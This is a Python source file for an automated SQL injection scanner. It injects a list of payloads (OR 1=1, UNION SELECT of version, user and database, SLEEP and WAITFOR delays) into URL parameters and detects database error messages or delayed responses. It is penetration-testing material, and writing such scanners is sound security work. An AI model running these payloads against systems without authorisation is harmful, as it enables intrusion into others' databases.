#!/usr/bin/env python3
"""
SQL Injection Scanner
Author: Nitin Dhurve
"""

import asyncio
from urllib.parse import urlparse, parse_qs, urlencode
import re

from core.scanner import Scanner

class SQLiScanner(Scanner):
    """SQL Injection Scanner"""
    
    def __init__(self, target, config=None):
        super().__init__(target, config)
        self.payloads = [
            "'", "''", "' OR '1'='1", "' OR 1=1--", "' OR '1'='1'--",
            "' UNION SELECT NULL--", "' UNION SELECT NULL,NULL--",
            "1' AND '1'='1", "1' AND '1'='2", "' AND SLEEP(5)--",
            "'; WAITFOR DELAY '00:00:05'--", "1' ORDER BY 1--",
            "1' ORDER BY 100--", "' UNION SELECT @@version--",
            "' UNION SELECT user()--", "' UNION SELECT database()--"
        ]
        self.error_patterns = [
            "mysql_fetch", "SQL syntax", "mysql_error", "ORA-[0-9]{5}",
            "PostgreSQL", "SQLite", "Microsoft.*ODBC", "Microsoft.*OLE DB",
            "Unclosed quotation mark", "You have an error in your SQL syntax",
            "Warning: mysql_", "valid MySQL result", "MySqlException",
            "Syntax error in SQL statement", "SQLite3::", "SQLSTATE"
        ]
    
    async def scan(self):
        """Scan for SQL injection vulnerabilities"""
        print(f"[*] Scanning {self.target} for SQL injection...")
        
        # Find parameters
        params = await self.find_parameters()
        
        for param in params:
            result = await self.test_parameter(param)
            if result:
                self.add_result(
                    vuln_type='SQL Injection',
                    severity='critical',
                    url=result['url'],
                    payload=result['payload'],
                    description=f"SQL injection found in parameter '{param['name']}'"
                )
        
        return self.results
    
    async def find_parameters(self):
        """Find URL parameters"""
        params = []
        parsed = urlparse(self.target)
        
        if parsed.query:
            query_params = parse_qs(parsed.query)
            for name, values in query_params.items():
                params.append({
                    'name': name,
                    'value': values[0] if values else '',
                    'url': self.target
                })
        else:
            # Common parameter names to test
            common_params = ['id', 'page', 'product', 'category', 'article', 
                           'post', 'user', 'name', 'news', 'detail', 'file']
            
            for param in common_params:
                test_url = f"{self.target}?{param}=1"
                response = await self.request(test_url)
                if response.get('status') == 200:
                    params.append({
                        'name': param,
                        'value': '1',
                        'url': test_url
                    })
        
        return params
    
    async def test_parameter(self, param):
        """Test a parameter for SQL injection"""
        for payload in self.payloads:
            result = await self.inject_payload(param, payload)
            if result:
                return {
                    'url': result['url'],
                    'payload': payload,
                    'type': result['type']
                }
        
        return None
    
    async def inject_payload(self, param, payload):
        """Inject payload into parameter"""
        parsed = urlparse(param['url'])
        query_params = parse_qs(parsed.query) if parsed.query else {}
        
        if parsed.query:
            query_params[param['name']] = [payload]
        else:
            query_params[param['name']] = [payload]
        
        new_query = urlencode(query_params, doseq=True)
        test_url = f"{parsed.scheme}://{parsed.netloc}{parsed.path}"
        if new_query:
            test_url += f"?{new_query}"
        
        start_time = asyncio.get_event_loop().time()
        response = await self.request(test_url)
        end_time = asyncio.get_event_loop().time()
        response_time = end_time - start_time
        
        if 'text' not in response:
            return None
        
        # Check for SQL errors
        for pattern in self.error_patterns:
            if re.search(pattern, response['text'], re.IGNORECASE):
                return {
                    'url': test_url,
                    'type': 'error-based'
                }
        
        # Check for time-based blind
        if 'sleep' in payload.lower() and response_time > 4:
            return {
                'url': test_url,
                'type': 'time-based',
                'delay': response_time
            }
        
        return None
